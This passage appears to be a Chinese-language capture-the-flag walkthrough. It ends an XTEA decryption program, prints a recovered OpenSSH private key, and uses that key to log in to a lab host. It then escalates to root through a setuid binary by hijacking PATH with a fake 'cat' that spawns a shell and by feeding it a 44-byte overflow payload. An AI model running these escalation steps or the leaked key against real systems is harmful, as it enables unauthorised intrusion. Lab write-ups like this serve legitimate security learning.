    while ((br = fread(&block, 1, 8, fin)) > 0) {
        if (br != 8) {
```

printf("\n警告：读取到不完整的数据块 (%zu 字节)，文件可能已损坏。\n", br);

```text
        }

        xtea_decrypt((uint32_t *)&block, key);
        fwrite(&block, 1, 8, fout);
    }

    fclose(fin);
    fclose(fout);
```

printf("\n解密完成。\n");

printf("注意：原始文件可能被填充了零字节以对齐 8 字节边界，因此输出文件末尾可能会有多余的空字节。\n");

```text
    return 0;
}



$ cat decrypted_file
-----BEGIN OPENSSH PRIVATE KEY-----
b3BlbnNzaC1rZXktdjEAAAAABG5vbmUAAAAEbm9uZQAAAAAAAAABAAAAMwAAAAtzc2gtZW
QyNTUxOQAAACDG60tqgYFFVx4ClSFGSIVssmKW6ibCoViuF9E8HQayZgAAAJBa9KyZWvSs
mQAAAAtzc2gtZWQyNTUxOQAAACDG60tqgYFFVx4ClSFGSIVssmKW6ibCoViuF9E8HQayZg
AAAEDkh1u30NCdjW5cB2TK+hkOBod+D7EKn6vZPHcyHL/ljMbrS2qBgUVXHgKVIUZIhWyy
YpbqJsKhWK4X0TwdBrJmAAAADWxkekBsb2NhbGhvc3Q=
-----END OPENSSH PRIVATE KEY-----

$ ssh-keygen -y -f id
ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIMbrS2qBgUVXHgKVIUZIhWyyYpbqJsKhWK4X0TwdBrJm ldz@localhost

$ pwncat-cs ldz@192.168.31.83 -i decrypted_file

(remote) ldz@localhost:/home/ldz$ id
uid=1000(ldz) gid=1000(ldz) groups=1000(ldz)

(remote) ldz@localhost:/home/ldz$ cat user.txt
flag{ce6560c893e5cfec48e0fd186dc03718}
```

pwncat 不太好用，后面用纯 SSH 了

```text
localhost:/opt$ ls -la
total 40
drwxr-xr-x    5 root     root          4096 Jun 25 01:42 .
drwxr-xr-x   21 root     root          4096 Jun 25 01:45 ..
drwx--x--x    4 root     root          4096 Jun 16 16:03 containerd
drw-------    2 root     root          4096 Jun 24 19:55 server
drw-------    3 root     root          4096 Jun 25 01:52 server2
-rwsr-xr-x    1 root     root         19968 Jun 25 01:33 vuln
```

很轻松发现有个 vuln 文件

```text
localhost:/opt$ ./vuln
AAAAAAAAAAAAA
flag = 0
password wrong
```

很明显 cat 可以劫持

```text
localhost:~$ cd
localhost:~$ echo "/bin/sh < /dev/pts/0" > cat # 构建一个名为 cat 的脚本，使高权限进程把 /bin/sh 的输入重定向到当前终端
localhost:~$ chmod +x cat
localhost:~$ (printf 'A%.0s' $(seq 1 44); printf '\x01\x00\x00\x00') > p # 写入 44 个 'A' + 4 字节 0x00000001（小端）到 p
localhost:~$ export PATH=/home/ldz:$PATH
localhost:~$ cd /opt
localhost:/opt$ ./vuln < /home/ldz/p
/opt # id
uid=0(root) gid=1000(ldz) groups=1000(ldz)
/opt # cd /root
/root # id
uid=0(root) gid=1000(ldz) groups=1000(ldz)

/opt # cat /root/root.txt
flag{98ecb90d5dcef41e1bd18f47697f287a}
```
